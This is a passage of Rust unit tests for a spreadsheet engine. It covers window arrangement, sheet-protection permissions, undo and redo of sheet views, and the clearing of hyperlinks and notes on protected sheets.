    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0);

    // The most recently active window is window 2: the file records its sheet.
    s.execute_in(crate::Target::Window(second), "file.save", json!({"path": path})).unwrap();
    let mut t = Session::new();
    t.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(t.doc().unwrap().wb.active_sheet(), 1);
    s.activate_window(first);
    s.execute("file.save", json!({"path": path})).unwrap();
    let mut t = Session::new();
    t.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(t.doc().unwrap().wb.active_sheet(), 0);
}

#[test]
fn arrange_all_picks_the_visible_windows_active_first() {
    let mut s = s();
    let book1 = s.active_window().unwrap();
    let book1b = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("file.new", json!({})).unwrap();
    let book2 = s.active_window().unwrap();
    let r = s.execute("view.arrangeAll", json!({})).unwrap();
    assert_eq!(r, json!({"arrange": "tiled", "windows": [book2, book1, book1b]}));
    s.execute("window.activate", json!({"window": book1b})).unwrap();
    s.execute("view.hideWindow", json!({"window": book2})).unwrap();
    let r = s.execute("view.arrangeAll", json!({"arrange": "cascade", "activeWorkbook": true})).unwrap();
    assert_eq!(r, json!({"arrange": "cascade", "windows": [book1b, book1]}));
    assert!(s.execute("view.arrangeAll", json!({"arrange": "diagonal"})).is_err());
}

#[test]
fn hide_unhide_and_switch_by_window_id() {
    let mut s = s();
    let book1 = s.doc().unwrap().uid;
    let w1 = s.active_window().unwrap();
    let w2 = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("file.new", json!({})).unwrap();
    let w3 = s.active_window().unwrap();
    s.execute("view.hideWindow", json!({})).unwrap();
    assert_eq!(s.active_window(), Some(w2), "the most recent visible window comes forward");
    let list = s.execute("window.list", json!({})).unwrap();
    let rows = list.as_array().unwrap();
    assert_eq!(rows.len(), 3);
    assert_eq!((rows[0]["window"].as_u64(), rows[0]["title"].as_str(), rows[0]["doc"].as_u64()), (Some(w1), Some("Book1:1"), Some(book1)));
    assert_eq!((rows[2]["title"].as_str(), rows[2]["hidden"].as_bool()), (Some("Book2"), Some(true)));
    assert_eq!(rows[1]["active"].as_bool(), Some(true));
    s.execute("view.unhideWindow", json!({})).unwrap();
    assert_eq!(s.active_window(), Some(w3));
    assert!(!s.window(w3).unwrap().hidden);
    // A workbook id goes to that workbook's most recent window.
    s.execute("view.switchWindows", json!({"doc": book1})).unwrap();
    assert_eq!(s.active_window(), Some(w2));
    assert!(s.execute("window.activate", json!({"window": 999})).is_err());
    assert_eq!(s.active_window(), Some(w2));
}

#[test]
fn open_replaces_an_untouched_blank_workbook_and_its_windows() {
    let mut s = s();
    s.execute("view.newWindow", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-open-blank-{}.csv", std::process::id()));
    std::fs::write(&path, "a,b\n1,2\n").unwrap();
    s.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(s.documents().len(), 1);
    assert_eq!(s.windows().len(), 1, "the blank workbook's windows closed with it");
    assert_eq!(s.windows()[0].doc_uid, s.doc().unwrap().uid);
}

// Batch 5, protect-format-rows: the blank C5 inherits the unlocked format of row 5.
#[test]
fn protected_line_format_rows_only_allows_geometry() -> crate::Result<()> {
    use gridcraft_model::{Color, Fill};

    let mut s = s();
    let c5 = CellRef::new(4, 2);
    let e7 = CellRef::new(6, 4);
    s.execute("home.rowHeight", json!({"rows": "5:5", "points": 15}))?;
    s.execute("home.lockCell", json!({"range": "5:5", "on": false}))?;

    s.execute("home.rowHeight", json!({"rows": "7:7", "points": 24}))?;
    s.execute("home.fillColor", json!({"range": "7:7", "color": "#FFFF00"}))?;
    s.execute("home.lockCell", json!({"range": "E7", "on": false}))?;
    let d = s.doc()?;
    let sh = d.wb.active().ok_or(crate::EngineError::NoDocument)?;
    assert_eq!(sh.row_height(4), 20.);
    assert_eq!(sh.row_height(6), 32.);
    let control = d.wb.styles.get(sh.style_id(e7));
    assert_eq!(control.fill, Fill::solid(Color::Rgb(0xFFFF00)));
    assert!(!control.protection.locked);
    assert!(sh.cell(c5).is_none());
    let before_c5 = sh.style_id(c5);
    assert!(!d.wb.styles.get(before_c5).protection.locked);

    s.execute("review.protectSheet", json!({"formatRows": true}))?;
    s.execute("home.rowHeight", json!({"rows": "5:5", "points": 30}))?;
    for (cmd, params) in [
        ("home.fillColor", json!({"range": "5:5", "color": "#FFFF00"})),
        ("home.lockCell", json!({"range": "5:5", "on": true})),
        ("home.lockCell", json!({"range": "C5", "on": true})),
    ] {
        assert_line_edit_refused(&mut s, cmd, params, "protected sheet");
    }
    let sh = s.doc()?.wb.active().ok_or(crate::EngineError::NoDocument)?;
    assert_eq!(sh.row_height(4), 40.);
    assert_eq!(sh.style_id(c5), before_c5);
    assert!(sh.cell(c5).is_none());

    s.execute("home.hideRows", json!({"rows": "5:5"}))?;
    assert_eq!(s.doc()?.wb.active().map(|sh| sh.row_height(4)), Some(0.));
    s.execute("home.unhideRows", json!({"rows": "5:5"}))?;
    assert_eq!(s.doc()?.wb.active().map(|sh| sh.row_height(4)), Some(40.));
    Ok(())
}

// The column mapping comes from Microsoft's worksheet protection options, not the Batch 5 probe.
#[test]
fn protected_line_format_columns_only_allows_geometry() -> crate::Result<()> {
    let mut s = s();
    s.execute("review.protectSheet", json!({"formatColumns": true}))?;
    s.execute("home.columnWidth", json!({"cols": "C:C", "width": 120}))?;
    for (cmd, params) in [
        ("home.fillColor", json!({"range": "C:C", "color": "#FFFF00"})),
        ("home.bold", json!({"range": "C:C", "on": true})),
        ("home.cellStyle", json!({"range": "C:C", "name": "Good"})),
    ] {
        assert_line_edit_refused(&mut s, cmd, params, "protected sheet");
    }
    let width = |s: &Session| -> crate::Result<Option<f32>> { Ok(s.doc()?.wb.active().map(|sh| sh.col_width(2))) };
    assert_eq!(width(&s)?, Some(120.));
    s.execute("home.hideColumns", json!({"cols": "C:C"}))?;
    assert_eq!(width(&s)?, Some(0.));
    s.execute("home.unhideColumns", json!({"cols": "C:C"}))?;
    assert_eq!(width(&s)?, Some(120.));

    s.execute("review.protectSheet", json!({"formatCells": true}))?;
    assert_line_edit_refused(&mut s, "home.columnWidth", json!({"cols": "C:C", "width": 150}), "Formatting columns");
    s.execute("home.fillColor", json!({"range": "C:C", "color": "#FFFF00"}))?;
    Ok(())
}

#[test]
fn protected_line_format_default_width_requires_format_columns() -> crate::Result<()> {
    let mut s = s();
    s.execute("review.protectSheet", json!({"formatCells": true}))?;
    assert_line_edit_refused(&mut s, "home.defaultWidth", json!({"width": 150}), "Formatting columns");

    s.execute("review.protectSheet", json!({"formatColumns": true}))?;
    s.execute("home.defaultWidth", json!({"width": 100}))?;
    assert_eq!(s.doc()?.wb.active().map(|sh| sh.default_col_width), Some(100.));
    Ok(())
}

/// Integration X51 (X44 × X47): with only Format Rows allowed, a direct fill of a whole row is
/// refused (X47, measured), while a whole-row paste still carries the source row's line style
/// and outline level (X25/X44 transfer, which X47 leaves outside its direct-setter rule).
#[test]
fn protected_format_rows_refuses_direct_row_fill_but_whole_row_paste_carries_line_format() -> crate::Result<()> {
    use gridcraft_model::{Color, Fill};

    let mut s = s();
    for rows in ["2:2", "5:5"] {
        s.execute("home.lockCell", json!({"range": rows, "on": false}))?;
    }
    s.execute("home.fillColor", json!({"range": "2:2", "color": "#FFFF00"}))?;
    std::sync::Arc::make_mut(&mut s.doc_mut()?.wb).sheet_mut(0).ok_or(crate::EngineError::NoDocument)?.rows.entry(1).or_default().outline = 1;
    s.execute("review.protectSheet", json!({"formatRows": true}))?;
    assert_line_edit_refused(&mut s, "home.fillColor", json!({"range": "5:5", "color": "#FFFF00"}), "protected sheet");

    s.execute("edit.copy", json!({"range": "2:2"}))?;
    s.execute("edit.paste", json!({"at": "A5"}))?;
    let d = s.doc()?;
    let sh = d.wb.active().ok_or(crate::EngineError::NoDocument)?;
    assert_eq!(sh.rows.get(&4).map(|l| l.outline), Some(1));
    let style = d.wb.styles.get(sh.style_id(CellRef::new(4, 3)));
    assert_eq!(style.fill, Fill::solid(Color::Rgb(0xFFFF00)));
    assert!(!style.protection.locked);
    Ok(())
}

#[test]
fn format_cells_permission_on_a_protected_sheet_cannot_unlock_cells() {
    // Formatting may be allowed on a protected sheet; the permission can't serve as a key to
    // content edits, so the format cells may not drop a cell's `locked` flag.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B2", "input": "hi"})).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.fontName", json!({"name": "Arial"})).unwrap();
    let err = s.execute("home.lockCell", json!({"range": "B2", "on": false})).expect_err("unlock through formatting");
    assert!(err.to_string().contains("protected"), "{err}");
    assert!(s.execute("cell.set", json!({"cell": "B2", "input": "x"})).is_err(), "B2 stays locked");
    // The same calls run once the sheet is unprotected.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("home.lockCell", json!({"range": "B2", "on": false})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "x"})).unwrap();
    assert_eq!(v(&s, "B2"), Value::text("x"));
}

#[test]
fn move_columns_checks_the_protection_of_the_named_sheet() {
    // The move's protection checks must authorize the sheet it modifies, not whichever sheet
    // happens to be active while the command names another one.
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "P"})).unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    let err = s.execute("sheet.moveColumns", json!({"sheet": "P", "cols": "B:C", "before": 4})).expect_err("moving columns on a protected sheet");
    assert!(err.to_string().contains("protected"), "{err}");
    let pv: Vec<Value> = {
        let d = s.doc().unwrap();
        let sh = &d.wb.sheets[d.wb.sheet_index("P").unwrap()];
        (0..4).map(|c| sh.value(CellRef::new(0, c as u32))).collect()
    };
    assert_eq!(pv, vec![Value::number(1.0), Value::number(2.0), Value::number(3.0), Value::number(4.0)]);
    // The active, unprotected sheet moves fine.
    s.execute("range.setValues", json!({"range": "A1", "values": [["A", "B", "C", "D"]]})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "B:B", "before": 4})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("A"));
}

#[test]
fn move_columns_checks_the_protection_of_a_sheet_named_by_its_range() {
    // A `Sheet!` range or cell picks the sheet the move modifies; the protection checks must
    // authorize that sheet too, not the active one.
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "P"})).unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    for key in ["range", "cell"] {
        let err = s.execute("sheet.moveColumns", json!({key: "P!A1", "cols": "B:C", "before": 4})).expect_err("moving columns on a protected sheet");
        assert!(err.to_string().contains("protected"), "{err}");
    }
    let d = s.doc().unwrap();
    let sh = &d.wb.sheets[d.wb.sheet_index("P").unwrap()];
    let pv: Vec<Value> = (0..4).map(|c| sh.value(CellRef::new(0, c))).collect();
    assert_eq!(pv, vec![Value::number(1.0), Value::number(2.0), Value::number(3.0), Value::number(4.0)]);
}

#[test]
fn sorting_cannot_unlock_a_locked_cell_by_moving_equal_content_onto_it() {
    // An unlocked 2 sorted onto a locked 2 leaves the content as it was, but would make the cell
    // editable; the sort is refused instead.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[2], [2], [1]]})).unwrap();
    s.execute("home.lockCell", json!({"range": "A1", "on": false})).unwrap();
    s.execute("home.lockCell", json!({"range": "A3", "on": false})).unwrap();
    s.execute("review.protectSheet", json!({"sort": true})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let err =
        s.execute("data.sort", json!({"range": "A1:A3", "header": false, "keys": [{"column": "A", "order": "asc"}]})).expect_err("sort unlocking A2");
    assert!(err.to_string().contains("protected sheet"), "{err}");
    assert_eq!(*s.doc().unwrap().wb, *before);
    assert!(s.execute("cell.set", json!({"cell": "A2", "input": "9"})).is_err(), "A2 stays locked");
}

#[test]
fn a_script_cannot_switch_windows() {
    // Stored scripts are scoped to their workbook: a step that activates another window would
    // point every later step at another open document, so it is refused before any step runs.
    let mut s = s();
    s.execute("automate.newScript", json!({"name": "t", "commands": [{"command": "window.activate", "params": {"index": 0}}]})).unwrap();
    s.execute("automate.trustScripts", json!({"trusted": true})).unwrap();
    let err = s.execute("automate.runScript", json!({"name": "t"})).expect_err("script switching windows");
    assert!(err.to_string().contains("window.activate"), "{err}");
    s.execute("automate.newScript", json!({"name": "sw", "commands": [{"command": "view.switchWindows", "params": {"doc": 1}}]})).unwrap();
    let err = s.execute("automate.runScript", json!({"name": "sw"})).expect_err("script switching windows from the View tab");
    assert!(err.to_string().contains("view.switchWindows"), "{err}");
    // A benign script runs.
    s.execute("automate.newScript", json!({"name": "ok", "commands": [{"command": "cell.set", "params": {"cell": "A1", "input": "=1+1"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "ok"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(2.0));
}

mod chart_data;
mod check_boxes;
mod controls;
mod drawing_lines;
mod drop_downs;
mod equation;
mod json_golden;
mod macros;
mod objects;
mod python_cells;
mod python_commands;
mod python_files;
mod rich_text;
mod table_name_scopes;

#[test]
fn text_to_columns_keeps_a_mid_field_quote() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "'5\" pipe,abc"})).unwrap();
    s.execute("data.textToColumns", json!({"range": "A1", "delimiters": [","]})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("5\" pipe"));
    assert_eq!(v(&s, "B1"), Value::text("abc"));
}

mod seams;
mod sheet_copy_names;
mod sheet_copy_tables;

#[test]
fn a_saved_workbook_keeps_its_values_until_an_edit_reaches_them() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A1*2"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=10"})).unwrap();
    let mut wb = (*s.doc().unwrap().wb).clone();
    // The values a file would have saved, not the ones the formulas give.
    for (a, n) in [("B1", 99.0), ("C1", 7.0)] {
        let sheet = std::sync::Arc::make_mut(&mut wb.sheets[0]);
        let c = CellRef::parse(a).unwrap();
        let mut cell = sheet.cells.get(c).unwrap().clone();
        cell.value = Value::Number(n);
        sheet.set_cell(c, cell);
    }
    let mut saved = Session::new();
    saved.add_document(crate::DocState::from_saved(wb, None, "saved".into(), crate::Trust::FromFile));
    assert_eq!(v(&saved, "B1"), Value::Number(99.0));
    saved.execute("cell.set", json!({"cell": "A1", "input": "3"})).unwrap();
    assert_eq!(v(&saved, "B1"), Value::Number(6.0));
    assert_eq!(v(&saved, "C1"), Value::Number(7.0));
}

/// A per-test unique suffix for temp dir names.
#[cfg(not(target_arch = "wasm32"))]
fn unique_nonce() -> u64 {
    static N: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    N.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
}

/// Protect Sheet's Delete Rows and Delete Columns delete a line only when every cell in it is
/// unlocked, as Excel does ("You are trying to delete a row that contains a locked cell"). The
/// line-level check read a line without a format of its own as carrying the default style, which
/// is locked, so every delete was refused however the permission was set; a cell the sheet does
/// not store is judged by the format it shows, its row's, then its column's, then the default.
#[test]
fn a_protected_sheet_deletes_blank_lines_when_the_normal_style_is_unlocked() {
    // A file whose Normal style is unlocked leaves every unformatted cell unlocked, stored or not.
    let mut sess = s();
    sess.execute("review.protectSheet", json!({})).unwrap();
    {
        let d = sess.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        let mut normal = wb.styles.get(gridcraft_model::StyleId::DEFAULT).clone();
        normal.protection.locked = false;
        wb.styles = gridcraft_model::StyleTable::with_default(normal);
        // The sheet must be protected, or the deletes below would pass without checking anything.
        let p = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()).expect("review.protectSheet protected sheet 0");
        p.delete_rows = true;
        p.delete_columns = true;
        d.wb = std::sync::Arc::new(wb);
    }
    sess.execute("selection.set", json!({"range": "A7:A7"})).unwrap();
    assert!(sess.execute("home.deleteRows", json!({})).is_ok(), "a blank row of unlocked default cells");
    sess.execute("selection.set", json!({"range": "F1:F1"})).unwrap();
    assert!(sess.execute("home.deleteColumns", json!({})).is_ok(), "a blank column of unlocked default cells");
}

#[test]
fn a_protected_sheet_deletes_lines_when_it_says_so() {
    fn grant(sess: &mut Session) {
        let d = sess.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        if let Some(p) = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()) {
            p.delete_rows = true;
            p.delete_columns = true;
        }
        d.wb = std::sync::Arc::new(wb);
    }
    // Values in A1:A3, the given ranges unlocked (or locked again) in order, then protected.
    let book = |locks: &[(&str, bool)], granted: bool| {
        let mut sess = s();
        for (c, v) in [("A1", "1"), ("A2", "2"), ("A3", "3")] {
            sess.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        for (range, on) in locks {
            sess.execute("home.lockCell", json!({"range": range, "on": on})).unwrap();
        }
        sess.execute("review.protectSheet", json!({})).unwrap();
        if granted {
            grant(&mut sess);
        }
        sess
    };
    let delete = |sess: &mut Session, what: &str, at: &str| {
        sess.execute("selection.set", json!({"range": format!("{at}:{at}")})).unwrap();
        sess.execute(what, json!({})).is_ok()
    };
    let (rows, cols) = ("home.deleteRows", "home.deleteColumns");
    const SHEET: &str = "A1:XFD1048576";

    // Granted, over whole rows the user unlocked: the row goes, and the rows below move up.
    let mut sess = book(&[("A1:XFD10", false)], true);
    assert!(delete(&mut sess, rows, "A1"), "an unlocked row is deleted");
    assert_eq!((v(&sess, "A1"), v(&sess, "A2")), (Value::Number(2.0), Value::Number(3.0)));
    // Its columns still have locked cells below row 10, so a column is not deleted.
    assert!(!delete(&mut sess, cols, "A1"), "a column with locked cells stays");

    // Granted, over a whole column the user unlocked: the column goes.
    let mut sess = book(&[("A1:A1048576", false)], true);
    assert!(delete(&mut sess, cols, "A1"), "an unlocked column is deleted");
    assert_eq!(v(&sess, "A1"), Value::Empty);

    // Granted, with the whole sheet unlocked: blank lines go too, judged by their columns' format.
    let mut sess = book(&[(SHEET, false)], true);
    assert!(delete(&mut sess, rows, "A7"), "a blank row under unlocked columns");
    assert!(delete(&mut sess, cols, "F1"), "a blank unlocked column");

    // Not granted: refused, and the rows stay.
    let mut sess = book(&[(SHEET, false)], false);
    assert!(!delete(&mut sess, rows, "A1"), "Delete rows is off");
    assert!(!delete(&mut sess, cols, "A1"), "Delete columns is off");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, but only a block of cells is unlocked: the rest of each line is locked by default,
    // so neither its rows nor its columns are deleted.
    let mut sess = book(&[("A1:D10", false)], true);
    assert!(!delete(&mut sess, rows, "A1"), "E1 onwards are locked");
    assert!(!delete(&mut sess, cols, "A1"), "A11 onwards are locked");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, nothing unlocked: a blank line is locked by the default like any other, and a line
    // with a locked value in it is refused by that cell.
    let mut sess = book(&[], true);
    assert!(!delete(&mut sess, rows, "A7"), "a blank row of default cells is locked");
    assert!(!delete(&mut sess, cols, "F1"), "a blank column of default cells is locked");
    assert!(!delete(&mut sess, rows, "A1"), "locked cells are not deleted");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, the sheet unlocked but row 5 locked again by a format of its own: row 5 is refused,
    // and so is every column, since row 5's format comes before a column's in each cell it crosses.
    // The format has to go on before the sheet is protected, since changing a format on a
    // protected sheet is itself refused.
    let mut sess = book(&[(SHEET, false), ("A5:XFD5", true)], true);
    assert!(!delete(&mut sess, rows, "A5"), "a locked row format refuses");
    assert!(!delete(&mut sess, cols, "B1"), "B5 is locked by its row");
    assert!(delete(&mut sess, rows, "A6"), "the rows beside it are not");

    // An unprotected sheet is untouched by any of this.
    let mut sess = s();
    sess.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    sess.execute("home.deleteRows", json!({})).unwrap();
}

/// Normal, Page Layout and Page Break Preview are not undo steps (as in Excel), so undoing or
/// redoing an edit keeps each sheet in the view it is in now, instead of putting back the view
/// of the snapshot it swaps in. Found through the command-sequence fuzz (seed 177).
#[test]
fn undo_and_redo_keep_each_sheets_view() {
    use gridcraft_model::SheetViewMode;
    let view = |s: &Session, i: usize| s.doc().unwrap().wb.sheet(i).unwrap().view;
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_eq!(view(&s, 0), SheetViewMode::PageBreakPreview, "undo leaves the view alone");
    s.execute("view.pageLayout", json!({})).unwrap();
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    assert_eq!(view(&s, 0), SheetViewMode::PageLayout, "redo leaves the view alone");

    // Undoing a rename: the sheet is found at its position under the restored name.
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Renamed"})).unwrap();
    s.execute("view.normal", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_ne!(s.doc().unwrap().wb.sheet(0).unwrap().name, "Renamed");
    assert_eq!(view(&s, 0), SheetViewMode::Normal);

    // Undoing a new sheet: the other sheets keep theirs.
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Extra"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheets.len(), 1);
    assert_eq!(view(&s, 0), SheetViewMode::PageBreakPreview);
}

#[test]
fn a_multi_step_undo_keeps_views_through_each_step() {
    // A rename and a new sheet undone in one call: neither the name nor the sheet count matches
    // between the first and last workbook, so the view is carried step by step.
    let mut s = s();
    let first = s.doc().unwrap().wb.sheet(0).unwrap().name.clone();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Renamed"})).unwrap();
    s.execute("view.pageBreakPreview", json!({"sheet": 0})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Extra"})).unwrap();
    s.execute("edit.undo", json!({"steps": 2})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.sheets.len(), 1);
    assert_eq!(d.wb.sheet(0).unwrap().name, first);
    assert_eq!(d.wb.sheet(0).unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
    s.execute("edit.redo", json!({"steps": 2})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.sheets.len(), d.wb.sheet(0).unwrap().name.as_str()), (2, "Renamed"));
    assert_eq!(d.wb.sheet(0).unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
}

#[test]
fn a_view_kept_through_redo_doesnt_make_the_saved_workbook_dirty() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    {
        let d = s.doc_mut().unwrap();
        d.saved = d.wb.clone();
    }
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("edit.redo", json!({})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.active().unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
    assert!(!d.is_dirty(), "back at the saved edits, the view alone isn't a change");
}

#[test]
fn workbook_display_options_are_commands() {
    // #3101: Show sheet tabs / horizontal / vertical scroll bar, toggling without `on`, saved with
    // the workbook and undoable.
    let mut s = Session::new();
    s.new_workbook();
    let view = |s: &Session| s.doc().unwrap().wb.view;
    assert_eq!(s.execute("view.showSheetTabs", json!({})).unwrap()["on"], json!(false));
    assert_eq!(s.execute("view.showHorizontalScrollBar", json!({"on": false})).unwrap()["on"], json!(false));
    assert_eq!(s.execute("view.showVerticalScrollBar", json!({"on": false})).unwrap()["on"], json!(false));
    let v = view(&s);
    assert!(!v.show_sheet_tabs && !v.show_horizontal_scroll && !v.show_vertical_scroll);
    let (back, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap()).unwrap();
    assert_eq!(back.view, v, "saved with the workbook");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(view(&s).show_vertical_scroll);
    assert_eq!(s.execute("view.showSheetTabs", json!({})).unwrap()["on"], json!(true), "toggles back");
}

/// A link from a file can sit on a cell with nothing stored in it, past the used range (or on a
/// sheet with no cells at all). Clear Hyperlinks, and Remove Hyperlink in the cell menu, must
/// still remove it.
#[test]
fn clear_hyperlinks_removes_links_on_cells_with_nothing_stored() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true };
    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().hyperlinks.insert(c5, link());
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    assert!(!s.doc().unwrap().wb.active().unwrap().hyperlinks.contains_key(&c5), "the link past the used range is removed");

    // No cells at all.
    s.execute("edit.clearAll", json!({"range": "A1"})).unwrap();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().hyperlinks.insert(a1, link());
    s.execute("edit.clearHyperlinks", json!({"range": "A1"})).unwrap();
    assert!(!s.doc().unwrap().wb.active().unwrap().hyperlinks.contains_key(&a1), "the link on an empty sheet is removed");
}

/// Notes and links aren't cell contents, so the cell comparison that guards a protected sheet
/// doesn't see them go: Clear Hyperlinks and Clear Comments refuse locked cells themselves,
/// stored or not.
#[test]
fn clearing_links_and_notes_respects_sheet_protection() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true };
    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.hyperlinks.insert(a1, link());
        sh.hyperlinks.insert(c5, link());
    }
    s.execute("review.newNote", json!({"cell": "C5", "text": "note", "author": "Example"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    for (cmd, range) in [("edit.clearHyperlinks", "A1"), ("edit.clearHyperlinks", "C5"), ("edit.clearComments", "C5")] {
        assert!(s.execute(cmd, json!({"range": range})).is_err(), "{cmd} on locked {range}");
    }
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert!(sh.hyperlinks.contains_key(&a1) && sh.hyperlinks.contains_key(&c5) && sh.comments.contains_key(&c5), "nothing removed");

    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("edit.clearHyperlinks", json!({"range": "A1:C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "C5"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert!(sh.hyperlinks.is_empty() && sh.comments.is_empty());
}

/// A removed link or note is a change to its cell even when nothing is stored there, so a
/// recorded macro's footprint lists it.
#[test]
fn clearing_links_and_notes_records_their_cells() {
    let mut s = s();
    let c5 = CellRef::parse("C5").unwrap();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb)
        .sheet_mut(0)
        .unwrap()
        .hyperlinks
        .insert(c5, gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true });
    s.execute("review.newNote", json!({"cell": "D7", "text": "note", "author": "Example"})).unwrap();
    s.doc_mut().unwrap().touched = Some(Vec::new());
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "D7"})).unwrap();
    let touched: Vec<String> = s.doc().unwrap().touched.clone().unwrap_or_default().into_iter().map(|(_, c)| c.a1()).collect();
    assert!(touched.contains(&"C5".to_string()) && touched.contains(&"D7".to_string()), "{touched:?}");
}

/// The locked-cell check for notes and links keeps Allow Edit Ranges: a range without a password
/// allows them at once, one with a password once it's unlocked in this session.
#[test]
fn clearing_links_and_notes_keeps_allow_edit_ranges() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true };
    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.hyperlinks.insert(a1, link());
        sh.hyperlinks.insert(c5, link());
    }
    s.execute("review.newNote", json!({"cell": "C5", "text": "note", "author": "Example"})).unwrap();
    // Ranges are added before protecting: a protected sheet refuses `add`.
    s.execute("review.allowEditRanges", json!({"action": "add", "title": "Open", "range": "A1"})).unwrap();
    s.execute("review.allowEditRanges", json!({"action": "add", "title": "Kept", "range": "C5", "password": "example"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();

    s.execute("edit.clearHyperlinks", json!({"range": "A1"})).unwrap();
    assert!(s.execute("edit.clearComments", json!({"range": "C5"})).is_err(), "a password range stays locked until unlocked");
    s.execute("review.allowEditRanges", json!({"action": "unlock", "title": "Kept", "password": "example"})).unwrap();
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "C5"})).unwrap();
